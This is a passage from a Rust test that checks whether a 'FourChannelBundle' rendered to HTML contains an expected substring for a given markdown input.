        let bundle_html = String::from_utf8(bundle_res.output_bytes).expect("valid UTF-8");
        assert!(
            bundle_html.contains(expected),
            "FourChannelBundle -> Html for {md:?} should contain {expected:?}, got {bundle_html:?}"
        );
    }
}
